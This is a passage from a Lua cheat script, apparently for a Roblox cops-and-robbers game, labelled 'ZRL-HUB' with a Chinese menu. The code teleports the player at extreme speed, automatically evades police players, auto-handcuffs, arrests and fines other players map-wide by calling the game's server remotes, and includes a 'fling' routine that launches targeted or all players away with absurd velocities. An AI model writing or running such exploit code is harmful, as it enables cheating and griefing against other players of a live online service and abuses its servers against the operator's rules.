                hrp.CFrame = CFrame.new(targetPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
                stopFly()
                return
            end
            local moveDir = remaining.Unit
            local stepLen = math.min(flightConfig.speed * (1 / 60), distance)
            local steps   = math.max(1, math.ceil(stepLen / flightConfig.maxStepSize))
            local stepVec = (moveDir * stepLen) / steps
            for i = 1, steps do
                if not flightConfig.active then break end
                currentPos = currentPos + stepVec
                hrp.CFrame = CFrame.new(currentPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
            end
        end)
    end

    _G.FlyTo = startFlyTo
    _G.StopFly = stopFly
end)

run(function()
    local autoAvoidEnabled = false
    local detectionRange   = 30
    local teleportDistance = 50

    local function findSafePosition(currentPos)
        local direction = Vector3.new(math.random(-100,100), 0, math.random(-100,100)).Unit
        return currentPos + (direction * teleportDistance)
    end

    local function getPlayerRoot(player)
        local char = player.Character
        if not char then return nil end
        return char:FindFirstChild("HumanoidRootPart") or char.PrimaryPart
    end

    local function checkPolice()
        if not autoAvoidEnabled then return end
        local player    = game.Players.LocalPlayer
        local character = player.Character
        if not character then return end
        local humanoidRootPart = character:FindFirstChild("HumanoidRootPart")
        if not humanoidRootPart then return end
        for _, otherPlayer in ipairs(game.Players:GetPlayers()) do
            if otherPlayer ~= player then
                local team = otherPlayer.Team
                if team and team.Name == "Police" then
                    local targetRoot = getPlayerRoot(otherPlayer)
                    if targetRoot then
                        local distance = (humanoidRootPart.Position - targetRoot.Position).Magnitude
                        if distance < detectionRange then
                            if _G.FlyTo then
                                _G.FlyTo(findSafePosition(humanoidRootPart.Position))
                            else
                                humanoidRootPart.CFrame = CFrame.new(findSafePosition(humanoidRootPart.Position))
                            end
                            return
                        end
                    end
                end
            end
        end
    end

    safe("w",function() return sec_T6:AddToggle{"自动躲警察",false,function(state)
            autoAvoidEnabled = state
            WindUI:Notify({ Title = "自动躲警察", Content = state and "已开启" or "已关闭", Duration = 2 })
        end} end)
    safe("w",function() return sec_T6:AddSlider{"检测范围",5,200,30,function(value)
            detectionRange = value
        end} end)
    safe("w",function() return sec_T6:AddSlider{"传送距离",10,250,50,function(value)
            teleportDistance = value
        end} end)
    task.spawn(function()
        while task.wait(0.1) do
            checkPolice()
        end
    end)
end)
end
do
local tab_T7 = safe("tab",function() return Window:AddTab{"警察","grid"} end)
local sec_T7 = tab_T7 and safe("sec",function() return tab_T7:AddSection("警察") end)
local PoliceTab = sec_T7 or ({})
run = function(func) func() end

run(function()
    local Players     = game:GetService("Players")
    local RunService  = game:GetService("RunService")
    local LocalPlayer = Players.LocalPlayer

    local flightConfig = {
        active      = false,
        speed       = 100000,
        maxStepSize = 100,
        hrp         = nil,
        hum         = nil,
        connection  = nil,
    }

    local function stopFly()
        flightConfig.active = false
        if flightConfig.connection then
            flightConfig.connection:Disconnect()
            flightConfig.connection = nil
        end
        local char = LocalPlayer.Character
        local hum  = char and char:FindFirstChildOfClass("Humanoid")
        if hum then
            pcall(function()
                hum:ChangeState(Enum.HumanoidStateType.Running)
                hum.PlatformStand = false
            end)
        end
    end

    local function startFlyTo(targetPos)
        if flightConfig.active then
            stopFly()
        end
        local char = LocalPlayer.Character
        if not char then return end
        local hrp = char:FindFirstChild("HumanoidRootPart")
        local hum = char:FindFirstChildOfClass("Humanoid")
        if not hrp or not hum then return end

        flightConfig.hrp = hrp
        flightConfig.hum = hum
        flightConfig.active = true
        hum.PlatformStand = true

        flightConfig.connection = RunService.Heartbeat:Connect(function()
            if not flightConfig.active then return end
            if not hrp or not hrp.Parent then
                stopFly()
                return
            end

            local currentPos = hrp.Position
            local remaining  = targetPos - currentPos
            local distance   = remaining.Magnitude

            if distance < 2 then
                hrp.CFrame = CFrame.new(targetPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
                stopFly()
                return
            end

            local moveDir = remaining.Unit
            local stepLen = math.min(flightConfig.speed * (1 / 60), distance)

            local steps   = math.max(1, math.ceil(stepLen / flightConfig.maxStepSize))
            local stepVec = (moveDir * stepLen) / steps

            for i = 1, steps do
                if not flightConfig.active then break end
                currentPos = currentPos + stepVec
                hrp.CFrame = CFrame.new(currentPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
            end
        end)
    end

    _G.FlyTo = startFlyTo
    _G.StopFly = stopFly
end)

run(function()
    local Players           = game:GetService("Players")
    local ReplicatedStorage = game:GetService("ReplicatedStorage")
    local LocalPlayer       = Players.LocalPlayer

    local PoliceConfig = {
        Enabled          = false,
        Range            = 200,
        Delay            = 0.5,
        CombatCheck      = false,
        TeleportEnabled  = false,
        AllMapTeleport   = false,
        AllMapDelay      = 0.5,
        AutoArrest       = false,
    }

    local POLICE_STATION_POS = Vector3.new(3368.320068359375, -337.4142761230469, -428.8177185058594)
    local HANDCUFF_TIMEOUT   = 3.0
    local ARREST_TIMEOUT     = 3.0

    local WAIT_AFTER_CUFF_TP    = 0.2
    local WAIT_AFTER_ESCORT     = 0.8
    local WAIT_AFTER_TP_STATION = 0.5

    local PlayerFuncCache = nil
    local Arresting       = false

    local function getPlrPos(p)
        if not p then return nil end
        local ch = p.Character
        if ch then
            local part = ch:FindFirstChild("HumanoidRootPart")
                or ch:FindFirstChild("UpperTorso")
                or ch:FindFirstChild("Torso")
                or ch:FindFirstChild("Head")
            if part and part.Position.Magnitude > 1 then
                return part.Position
            end
        end
        local ap = p:GetAttribute("CharacterPosition")
            or p:GetAttribute("DelayedCharacterPosition")
        if ap and typeof(ap) == "Vector3" then
            return ap
        end
        return nil
    end

    local function getPlrLook(p)
        if not p or not p.Character then return nil end
        local hrp = p.Character:FindFirstChild("HumanoidRootPart")
        if hrp then return hrp.CFrame.LookVector end
        return nil
    end

    local function GetPolicePlayerFunc()
        if PlayerFuncCache then return PlayerFuncCache end
        local ok, remote = pcall(function()
            return ReplicatedStorage:WaitForChild("Remote", 3)
        end)
        if ok and remote then
            local ok2, func = pcall(function()
                return remote:WaitForChild("PlayerFunc", 3)
            end)
            if ok2 then
                PlayerFuncCache = func
                return func
            end
        end
        return nil
    end

    local function IsInCombat(player)
        if not PoliceConfig.CombatCheck then return true end
        if not player then return false end
        if player:GetAttribute("CombatMode") then return true end
        if player:GetAttribute("Pursuit") then return true end
        return false
    end

    local function IsCivilian(player)
        if not player then return false end
        local team = player.Team
        if not team then return false end
        return team.Name == "Civilian"
    end

    local function IsPrisoner(player)
        if not player or not player.Team then return false end
        return player.Team.Name == "Prisoner"
    end

    local function IsWanted(player)
        if not player then return false end
        local w = player:GetAttribute("WantedLevel")
        if w and w > 0 then return true end
        if player:GetAttribute("Pursuit") then return true end
        return false
    end

    local function IsTargetValid(player)
        if not player or player == LocalPlayer then return false end
        if not player.Parent then return false end
        if not IsWanted(player) then return false end
        if not IsCivilian(player) then return false end
        return getPlrPos(player) ~= nil
    end

    local function GetNearestWantedPlayer(range)
        local myPos = getPlrPos(LocalPlayer)
        if not myPos then return nil end
        local nearest, nearestDist = nil, range
        for _, plr in ipairs(Players:GetPlayers()) do
            if IsTargetValid(plr) then
                local p = getPlrPos(plr)
                local d = (p - myPos).Magnitude
                if d < nearestDist then
                    nearestDist, nearest = d, plr
                end
            end
        end
        return nearest
    end

    local function GetNearestWantedPlayerAllMap()
        local myPos = getPlrPos(LocalPlayer)
        if not myPos then return nil end
        local best, bestDist = nil, math.huge
        for _, plr in ipairs(Players:GetPlayers()) do
            if IsTargetValid(plr) then
                local p = getPlrPos(plr)
                local d = (p - myPos).Magnitude
                if d < bestDist then
                    bestDist, best = d, plr
                end
            end
        end
        return best
    end

    local function TeleportBehindPlayer(target)
        local targetPos = getPlrPos(target)
        if not targetPos then return end
        local look = getPlrLook(target)
        local dest
        if look then
            dest = targetPos - look * 3 + Vector3.new(0, 1, 0)
        else
            dest = targetPos + Vector3.new(0, 1, 0)
        end
        _G.FlyTo(dest)
    end

    local function TeleportToPos(pos)
        _G.FlyTo(pos)
    end

    local function TryHandcuff(pf, plr)
        if not pf or not plr then return end
        pcall(function()
            pf:InvokeServer("handcuff", plr, false)
        end)
    end

    local function DoAutoArrest(target)
        if not target then return false end
        local pf = GetPolicePlayerFunc()
        if not pf then return false end

        Arresting = true

        pcall(function()
            pf:InvokeServer("escortPlayer", "Arrested", target)
        end)
        task.wait(WAIT_AFTER_ESCORT)

        TeleportToPos(POLICE_STATION_POS)
        task.wait(WAIT_AFTER_TP_STATION)

        pcall(function()
            pf:InvokeServer("arrestClient", "jailArrestedPlayer", { ["player"] = target })
        end)

        local t = 0
        while t < ARREST_TIMEOUT do
            if IsPrisoner(target) then break end
            task.wait(0.1)
            t = t + 0.1
        end

        Arresting = false
        return IsPrisoner(target)
    end

    local function TeleportUntilCuffed(pickFunc, pf)
        local target = pickFunc()
        if not target then return false end

        local sentAt = nil
        local cuffed = false

        while (PoliceConfig.TeleportEnabled or PoliceConfig.AllMapTeleport) do
            if not target.Parent then return false end
            if not sentAt and not IsWanted(target) then return false end

            if sentAt and not IsWanted(target) then
                cuffed = true
                break
            end

            if sentAt and (os.clock() - sentAt) >= HANDCUFF_TIMEOUT then
                return false
            end

            TeleportBehindPlayer(target)

            if pf and not sentAt then
                TryHandcuff(pf, target)
                sentAt = os.clock()
            end
            task.wait()
        end

        if not cuffed then return false end

        TeleportBehindPlayer(target)
        task.wait(WAIT_AFTER_CUFF_TP)

        if PoliceConfig.AutoArrest then
            while Arresting do task.wait(0.1) end
            DoAutoArrest(target)
        end

        return true
    end

    local loopThread = nil

    local function startLoop()
        if loopThread then return end
        loopThread = task.spawn(function()
            while true do
                if PoliceConfig.Enabled then
                    local pf = GetPolicePlayerFunc()

                    if pf and not Arresting then
                        local myPos = getPlrPos(LocalPlayer)
                        if myPos then
                            for _, plr in ipairs(Players:GetPlayers()) do
                                if plr ~= LocalPlayer and IsInCombat(plr) and IsWanted(plr) and IsCivilian(plr) then
                                    local p = getPlrPos(plr)
                                    if p and (p - myPos).Magnitude <= PoliceConfig.Range then
                                        TryHandcuff(pf, plr)
                                    end
                                end
                            end
                        end
                    end

                    if PoliceConfig.AllMapTeleport then
                        local target = GetNearestWantedPlayerAllMap()
                        local done = TeleportUntilCuffed(function() return target end, pf)
                        if done and target then task.wait(PoliceConfig.AllMapDelay) end
                    elseif PoliceConfig.TeleportEnabled then
                        TeleportUntilCuffed(function()
                            return GetNearestWantedPlayer(PoliceConfig.Range)
                        end, pf)
                    else
                        task.wait(PoliceConfig.Delay)
                    end

                else
                    task.wait(1)
                end
            end
        end)
    end

    local function stopLoop()
        Arresting = false
        if loopThread then
            task.cancel(loopThread)
            loopThread = nil
        end
        if _G.StopFly then pcall(_G.StopFly) end
    end

    safe("w",function() return sec_T7:AddToggle{"自动铐",false,function(state)
            PoliceConfig.Enabled = state
            if state then startLoop() else stopLoop() end
            WindUI:Notify({
                Title = "ZRL-HUB",
                Content = state and "自动铐已开启" or "自动铐已关闭",
                Duration = 2
            })
        end} end)

    safe("w",function() return sec_T7:AddToggle{"自动传送",false,function(state)
            PoliceConfig.TeleportEnabled = state
        end} end)

    safe("w",function() return sec_T7:AddToggle{"全图传送",false,function(state)
            PoliceConfig.AllMapTeleport = state
        end} end)

    safe("w",function() return sec_T7:AddToggle{"自动逮捕",false,function(state)
            PoliceConfig.AutoArrest = state
        end} end)

    safe("w",function() return sec_T7:AddToggle{"战斗检测",false,function(state)
            PoliceConfig.CombatCheck = state
        end} end)

    safe("w",function() return sec_T7:AddSlider{"范围",10,1000,200,function(value)
            PoliceConfig.Range = value
        end} end)

    safe("w",function() return sec_T7:AddSlider{"间隔",0.1,3,0.5,function(value)
            PoliceConfig.Delay = value
        end} end)

    safe("w",function() return sec_T7:AddSlider{"全图传送间隔",0.1,5,0.5,function(value)
            PoliceConfig.AllMapDelay = value
        end} end)
end)

    safe("w",function() return   end)
run = function(func) func() end
run(function()
    local Players           = game:GetService("Players")
    local ReplicatedStorage = game:GetService("ReplicatedStorage")
    local LocalPlayer = Players.LocalPlayer
    local PlayerFunc  = nil
    local remote = ReplicatedStorage:FindFirstChild(S_REMOTE)
    if remote then
        PlayerFunc = remote:FindFirstChild(S_PF)
    end

    if not PlayerFunc then
        return
    end

    local Config = {
        Enabled = false,
        CheckInterval = 1.5,
        MaxDistance = 100,
        TicketCooldown = 1.5,
        NotifyResult = false,
        AllMap = false
    }

    local autoTicketCoroutine = nil

    local function processPlayerCitation(targetPlayer)
        if not targetPlayer or targetPlayer == LocalPlayer then return false end
        if not targetPlayer.Character or not targetPlayer.Character:FindFirstChild("HumanoidRootPart") then return false end
        local success1, violations = pcall(function()
            return PlayerFunc:InvokeServer("cite", targetPlayer)
        end)

        if not success1 or type(violations) ~= "table" then
            return false
        end

        local violationNames = {}
        for violationName, _ in pairs(violations) do
            table.insert(violationNames, violationName)
        end

        if #violationNames == 0 then
            return false
        end

        local success2, fineAmount = pcall(function()
            return PlayerFunc:InvokeServer("cite", violationNames)
        end)

        if not success2 or type(fineAmount) ~= "number" then
            return false
        end

        local success3, result = pcall(function()
            return PlayerFunc:InvokeServer("cite")
        end)

        if success3 and result == true then
            if Config.NotifyResult then
                WindUI:Notify({
                    Title = "罚单",
                    Content = "已向 " .. targetPlayer.Name .. " 开具罚单 $" .. tostring(fineAmount),
                    Duration = 3
                })
            end
            return true
        end

        return false
    end

    local function startAutoTicket()
        if autoTicketCoroutine then
            task.cancel(autoTicketCoroutine)
            autoTicketCoroutine = nil
        end

        autoTicketCoroutine = task.spawn(function()
            while Config.Enabled do
                if LocalPlayer.Team and LocalPlayer.Team.Name == "Police" then
                    local myRoot = LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("HumanoidRootPart")
                    for _, player in ipairs(Players:GetPlayers()) do
                        if player ~= LocalPlayer then
                            local targetRoot = player.Character and player.Character:FindFirstChild("HumanoidRootPart")
                            if targetRoot then
                                local dist
                                if Config.AllMap then
                                    dist = math.huge
                                else
                                    dist = (myRoot.Position - targetRoot.Position).Magnitude
                                end
                                if dist <= Config.MaxDistance then
                                    local hasViolations = player:GetAttribute("HasViolations")
                                    if hasViolations == true or hasViolations == nil then
                                        local cited = processPlayerCitation(player)
                                        if cited then
                                            task.wait(Config.TicketCooldown)
                                        end
                                    end
                                end
                            end
                        end
                    end
                end
                task.wait(Config.CheckInterval)
            end
        end)
    end

    local function stopAutoTicket()
        if autoTicketCoroutine then
            task.cancel(autoTicketCoroutine)
            autoTicketCoroutine = nil
        end
    end

    safe("w",function() return sec_T7:AddToggle{"自动开罚单",false,function(state)
            Config.Enabled = state
            if state then
                startAutoTicket()
            else
                stopAutoTicket()
            end
        end} end)
    safe("w",function() return sec_T7:AddToggle{"全图罚单",false,function(state)
            Config.AllMap = state
        end} end)
    safe("w",function() return sec_T7:AddToggle{"显示通知",false,function(state)
            Config.NotifyResult = state
        end} end)
    safe("w",function() return sec_T7:AddSlider{"检查间隔",0.1,5,1.5,function(value)
            Config.CheckInterval = value
        end} end)
    safe("w",function() return sec_T7:AddSlider{"最大距离",10,1000,100,function(value)
            Config.MaxDistance = value
        end} end)
    safe("w",function() return sec_T7:AddSlider{"罚单冷却",0.1,5,1.5,function(value)
            Config.TicketCooldown = value
        end} end)
end)

end
do
    local tab_T8 = safe("tab",function() return Window:AddTab{"甩飞","grid"} end)
    local sec_T8 = tab_T8 and safe("sec",function() return tab_T8:AddSection("甩飞") end)
    local about = sec_T8 or ({})
run = function(func) func() end

run(function()
    local Players     = game:GetService("Players")
    local RunService  = game:GetService("RunService")
    local LocalPlayer = Players.LocalPlayer

    if _G.FlyTo then return end

    local flightConfig = {
        active      = false,
        speed       = 100000,
        maxStepSize = 100,
        hrp         = nil,
        hum         = nil,
        connection  = nil,
    }

    local function stopFly()
        flightConfig.active = false
        if flightConfig.connection then
            flightConfig.connection:Disconnect()
            flightConfig.connection = nil
        end
        local char = LocalPlayer.Character
        local hum  = char and char:FindFirstChildOfClass("Humanoid")
        if hum then
            pcall(function()
                hum:ChangeState(Enum.HumanoidStateType.Running)
                hum.PlatformStand = false
            end)
        end
    end

    local function startFlyTo(targetPos)
        if flightConfig.active then
            stopFly()
        end
        local char = LocalPlayer.Character
        if not char then return end
        local hrp = char:FindFirstChild("HumanoidRootPart")
        local hum = char:FindFirstChildOfClass("Humanoid")
        if not hrp or not hum then return end

        flightConfig.hrp = hrp
        flightConfig.hum = hum
        flightConfig.active = true
        hum.PlatformStand = true

        flightConfig.connection = RunService.Heartbeat:Connect(function()
            if not flightConfig.active then return end
            if not hrp or not hrp.Parent then
                stopFly()
                return
            end
            local currentPos = hrp.Position
            local remaining  = targetPos - currentPos
            local distance   = remaining.Magnitude
            if distance < 2 then
                hrp.CFrame = CFrame.new(targetPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
                stopFly()
                return
            end
            local moveDir = remaining.Unit
            local stepLen = math.min(flightConfig.speed * (1 / 60), distance)
            local steps   = math.max(1, math.ceil(stepLen / flightConfig.maxStepSize))
            local stepVec = (moveDir * stepLen) / steps
            for i = 1, steps do
                if not flightConfig.active then break end
                currentPos = currentPos + stepVec
                hrp.CFrame = CFrame.new(currentPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
            end
        end)
    end

    _G.FlyTo = startFlyTo
    _G.StopFly = stopFly
end)

run(function()
    _G.LSConfig = {
        playernamedied = "",
        dropdown = {},
        AutoRefresh = false,
        RefreshInterval = 5,
        NameType = "用户名",
    }
end)

run(function()
    _G.LSServices = {
        Players = game:GetService("Players"),
        RunService = game:GetService("RunService"),
        Workspace = game:GetService("Workspace"),
        LocalPlayer = game:GetService("Players").LocalPlayer
    }
end)

run(function()
    _G.LSUtils = {
        shuaxinlb = function(zji)
            local LS      = _G.LSConfig
            local Players = _G.LSServices.Players
            LS.dropdown = {"所有人"}
            if zji == true then
                for _, player in pairs(Players:GetPlayers()) do
                    if LS.NameType == "昵称" then
                        table.insert(LS.dropdown, player.DisplayName)
                    else
                        table.insert(LS.dropdown, player.Name)
                    end
                end
            else
                local lp = Players.LocalPlayer
                for _, player in pairs(Players:GetPlayers()) do
                    if player ~= lp then
                        if LS.NameType == "昵称" then
                            table.insert(LS.dropdown, player.DisplayName)
                        else
                            table.insert(LS.dropdown, player.Name)
                        end
                    end
                end
            end
        end,
        getPlayerByName = function(name)
            local LS      = _G.LSConfig
            local Players = _G.LSServices.Players
            if name == "所有人" then return nil end
            local targetPlayer = nil
            if LS.NameType == "昵称" then
                for _, player in pairs(Players:GetPlayers()) do
                    if player.DisplayName == name then
                        targetPlayer = player
                        break
                    end
                end
            else
                targetPlayer = Players:FindFirstChild(name)
            end
            if not targetPlayer then
                for _, player in pairs(Players:GetPlayers()) do
                    if player.Name == name or player.DisplayName == name then
                        targetPlayer = player
                        break
                    end
                end
            end
            return targetPlayer
        end,
        startAutoRefresh = function(dropdownElement)
            _G.LSConfig.AutoRefresh = true
            task.spawn(function()
                while _G.LSConfig.AutoRefresh do
                    task.wait(_G.LSConfig.RefreshInterval)
                    pcall(function()
                        if _G.LSConfig.AutoRefresh then
                            _G.LSUtils.shuaxinlb(true)
                            if dropdownElement then
                                dropdownElement:Refresh(_G.LSConfig.dropdown, true)
                            end
                        end
                    end)
                end
            end)
        end,
        stopAutoRefresh = function()
            _G.LSConfig.AutoRefresh = false
        end,

        getPlrPos = function(p)
            if not p then return nil end
            local ch = p.Character
            if ch then
                local part = ch:FindFirstChild("HumanoidRootPart")
                    or ch:FindFirstChild("UpperTorso")
                    or ch:FindFirstChild("Torso")
                    or ch:FindFirstChild("Head")
                if part and part.Position.Magnitude > 1 then
                    return part.Position
                end
            end
            local ap = p:GetAttribute("CharacterPosition") or p:GetAttribute("DelayedCharacterPosition")
            if ap and typeof(ap) == "Vector3" then
                return ap
            end
            return nil
        end,

        teleportToPosition = function(targetPos, offsetY)
            if not targetPos then return false end
            offsetY = offsetY or 3
            local dest = targetPos + Vector3.new(0, offsetY, 0)
            _G.FlyTo(dest)
            return true
        end
    }
end)

run(function()
    _G.LSFling = {
        GetPlayer = function(Name, Player, AllBool)
            local Players = _G.LSServices.Players
            Name = Name:lower()
            if Name == "all" or Name == "others" or Name == "所有人" then
                AllBool = true
                return nil, AllBool
            elseif Name == "random" then
                local GetPlayers = Players:GetPlayers()
                if table.find(GetPlayers, Player) then
                    table.remove(GetPlayers, table.find(GetPlayers, Player))
                end
                if #GetPlayers == 0 then return nil, AllBool end
                return GetPlayers[math.random(#GetPlayers)], AllBool
            elseif Name ~= "random" and Name ~= "all" and Name ~= "others" and Name ~= "所有人" then
                for _, x in next, Players:GetPlayers() do
                    if x ~= Player then
                        if x.Name:lower():match("^" .. Name) then
                            return x, AllBool
                        elseif x.DisplayName:lower():match("^" .. Name) then
                            return x, AllBool
                        end
                    end
                end
            end
            return nil, AllBool
        end,

        SkidFling = function(TargetPlayer, Player, AllBool, Message)
            local Workspace = _G.LSServices.Workspace
            local LS        = _G.LSConfig

            if not TargetPlayer then return end

            local targetPos = _G.LSUtils.getPlrPos(TargetPlayer)
            if not targetPos then
                for _ = 1, 20 do
                    task.wait(0.1)
                    targetPos = _G.LSUtils.getPlrPos(TargetPlayer)
                    if targetPos then break end
                end
            end

            if targetPos then
                local myChr = Player.Character
                local myHrp = myChr and myChr:FindFirstChild("HumanoidRootPart")
                if myHrp then
                    local dist = (myHrp.Position - targetPos).Magnitude
                    if dist > 60 then
                        _G.LSUtils.teleportToPosition(targetPos, 3)
                        task.wait(0.15)
                    end
                else
                    _G.LSUtils.teleportToPosition(targetPos, 3)
                    task.wait(0.15)
                end
            end

            local Character  = Player.Character
            local Humanoid   = Character and Character:FindFirstChildOfClass("Humanoid")
            local RootPart   = Humanoid and Humanoid.RootPart
            local TCharacter = TargetPlayer.Character
            local THumanoid
            local TRootPart
            local THead
            local Accessory
            local Handle
            if TCharacter and TCharacter:FindFirstChildOfClass("Humanoid") then
                THumanoid = TCharacter:FindFirstChildOfClass("Humanoid")
            end
            if THumanoid and THumanoid.RootPart then
                TRootPart = THumanoid.RootPart
            end
            if TCharacter and TCharacter:FindFirstChild("Head") then
                THead = TCharacter.Head
            end
            if TCharacter and TCharacter:FindFirstChildOfClass("Accessory") then
                Accessory = TCharacter:FindFirstChildOfClass("Accessory")
            end
            if Accessory and Accessory:FindFirstChild("Handle") then
                Handle = Accessory.Handle
            end

            if Character and Humanoid and RootPart then
                if RootPart.Velocity.Magnitude < 50 then
                    getgenv().OldPos = RootPart.CFrame
                end

                if THumanoid and THumanoid.Sit and not AllBool then
                    return Message("玩家消失", "已停止", 5)
                end

                if THead then
                    Workspace.CurrentCamera.CameraSubject = THead
                elseif not THead and Handle then
                    Workspace.CurrentCamera.CameraSubject = Handle
                elseif THumanoid and TRootPart then
                    Workspace.CurrentCamera.CameraSubject = THumanoid
                end

                if not TCharacter or not TCharacter:FindFirstChildWhichIsA("BasePart") then
                    return
                end

                local FPos = function(BasePart, Pos, Ang)
                    RootPart.CFrame = CFrame.new(BasePart.Position) * Pos * Ang
                    Character:SetPrimaryPartCFrame(CFrame.new(BasePart.Position) * Pos * Ang)
                    RootPart.Velocity = Vector3.new(9e7, 9e7 * 10, 9e7)
                    RootPart.RotVelocity = Vector3.new(9e8, 9e8, 9e8)
                end

                local SFBasePart = function(BasePart)
                    local TimeToWait = 2
                    local Time       = tick()
                    local Angle      = 0
                    repeat
                        if RootPart and THumanoid then
                            if BasePart.Velocity.Magnitude < 50 then
                                Angle = Angle + 100
                                FPos(BasePart, CFrame.new(0, 1.5, 0) + THumanoid.MoveDirection * BasePart.Velocity.Magnitude / 1.25, CFrame.Angles(math.rad(Angle), 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(0, -1.5, 0) + THumanoid.MoveDirection * BasePart.Velocity.Magnitude / 1.25, CFrame.Angles(math.rad(Angle), 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(2.25, 1.5, -2.25) + THumanoid.MoveDirection * BasePart.Velocity.Magnitude / 1.25, CFrame.Angles(math.rad(Angle), 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(-2.25, -1.5, 2.25) + THumanoid.MoveDirection * BasePart.Velocity.Magnitude / 1.25, CFrame.Angles(math.rad(Angle), 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(0, 1.5, 0) + THumanoid.MoveDirection, CFrame.Angles(math.rad(Angle), 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(0, -1.5, 0) + THumanoid.MoveDirection, CFrame.Angles(math.rad(Angle), 0, 0))
                                task.wait()
                            else
                                FPos(BasePart, CFrame.new(0, 1.5, THumanoid.WalkSpeed), CFrame.Angles(math.rad(90), 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(0, -1.5, -THumanoid.WalkSpeed), CFrame.Angles(0, 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(0, 1.5, THumanoid.WalkSpeed), CFrame.Angles(math.rad(90), 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(0, 1.5, TRootPart.Velocity.Magnitude / 1.25), CFrame.Angles(math.rad(90), 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(0, -1.5, -TRootPart.Velocity.Magnitude / 1.25), CFrame.Angles(0, 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(0, 1.5, TRootPart.Velocity.Magnitude / 1.25), CFrame.Angles(math.rad(90), 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(0, -1.5, 0), CFrame.Angles(math.rad(90), 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(0, -1.5, 0), CFrame.Angles(0, 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(0, -1.5, 0), CFrame.Angles(math.rad(-90), 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(0, -1.5, 0), CFrame.Angles(0, 0, 0))
                                task.wait()
                            end
                        else
                            break
                        end
                    until BasePart.Velocity.Magnitude > 500 or BasePart.Parent ~= TargetPlayer.Character or TargetPlayer.Parent ~= _G.LSServices.Players or not TargetPlayer.Character == TCharacter or THumanoid.Sit or Humanoid.Health <= 0 or tick() > Time + TimeToWait
                end

                Workspace.FallenPartsDestroyHeight = 0 / 0
                local BV = Instance.new("BodyVelocity")
                BV.Name = "EpixVel"
                BV.Parent = RootPart
                BV.Velocity = Vector3.new(9e8, 9e8, 9e8)
                BV.MaxForce = Vector3.new(1 / 0, 1 / 0, 1 / 0)
                Humanoid:SetStateEnabled(Enum.HumanoidStateType.Seated, false)

                if TRootPart and THead then
                    if (TRootPart.CFrame.p - THead.CFrame.p).Magnitude > 5 then
                        SFBasePart(THead)
                    else
                        SFBasePart(TRootPart)
                    end
                elseif TRootPart and not THead then
                    SFBasePart(TRootPart)
                elseif not TRootPart and THead then
                    SFBasePart(THead)
                elseif not TRootPart and not THead and Accessory and Handle then
                    SFBasePart(Handle)
                else
                    BV:Destroy()
                    Humanoid:SetStateEnabled(Enum.HumanoidStateType.Seated, true)
                    return Message("ZRL-HUB", "已开/关", 5)
                end

                BV:Destroy()
                Humanoid:SetStateEnabled(Enum.HumanoidStateType.Seated, true)
                Workspace.CurrentCamera.CameraSubject = Humanoid
                Workspace.FallenPartsDestroyHeight = getgenv().FPDH

                task.wait(0.1)
            else
                return Message("玩家消失", "已停止", 5)
            end
        end
    }
end)

run(function()
    _G.LSUI = {}
end)

local LS          = _G.LSConfig
local Utils       = _G.LSUtils
local Services    = _G.LSServices
local Fling       = _G.LSFling
local Players     = Services.Players
local LocalPlayer = Services.LocalPlayer
Utils.shuaxinlb(true)
local PlayersDropdown = nil
safe("w",function() return sec_T8:AddDropdown{Name="选择玩家显示名称类型",Options={"用户名", "昵称"},Default=LS.NameType,Multi=false,Callback=function(value)
        LS.NameType = value
        Utils.shuaxinlb(true)
        if PlayersDropdown then
            PlayersDropdown:Refresh(LS.dropdown, true)
            if LS.playernamedied and LS.playernamedied ~= "" and LS.playernamedied ~= "所有人" then
                local targetPlayer = Utils.getPlayerByName(LS.playernamedied)
                if targetPlayer then
                    local newDisplayName = LS.NameType == "昵称" and targetPlayer.DisplayName or targetPlayer.Name
                    for _, option in ipairs(LS.dropdown) do
                        if option == newDisplayName then
                            PlayersDropdown:Set(option)
                            LS.playernamedied = option
                            break
                        end
                    end
                end
            end
        end
end} end)
safe("w",function() return sec_T8:AddDropdown{Name="选择玩家",Options=LS.dropdown,Default=LS.playernamedied,Multi=false,Callback=function(v)
        LS.playernamedied = v
    end} end)
safe("w",function() return sec_T8:AddButton{"刷新玩家列表","",function()
        Utils.shuaxinlb(true)
        PlayersDropdown:Refresh(LS.dropdown, true)
    end} end)
safe("w",function() return sec_T8:AddToggle{"自动刷新玩家列表",false,function(state)
        if state then
            Utils.startAutoRefresh(PlayersDropdown)
        else
            Utils.stopAutoRefresh()
        end
    end} end)
safe("w",function() return sec_T8:AddInput{"刷新间隔(秒)","输入",tostring(LS.RefreshInterval),function(v)
        local num = tonumber(v)
        if num and num > 0 then
            LS.RefreshInterval = num
        end
    end} end)
safe("w",function() return sec_T8:AddButton{"甩飞一次","",function()
        if LS.playernamedied == nil then return end
        local Targets = {}
        if LS.playernamedied == "所有人" then
            for _, player in pairs(Players:GetPlayers()) do
                if player ~= Players.LocalPlayer then
                    table.insert(Targets, player.Name)
                end
            end
        else
            local targetPlayer = Utils.getPlayerByName(LS.playernamedied)
            if targetPlayer then
                table.insert(Targets, targetPlayer.Name)
            else
                table.insert(Targets, LS.playernamedied)
            end
        end
        if #Targets == 0 then
            XPHUBNotification:Notification({
                Title = "ZRL Hub",
                Text = "没有可甩飞的玩家",
                Icon = "rbxassetid://18941716391",
                Duration = 3
            })
            return
        end
        local Player  = Players.LocalPlayer
        local AllBool = false
        local Message = function(_Title, _Text, Time)
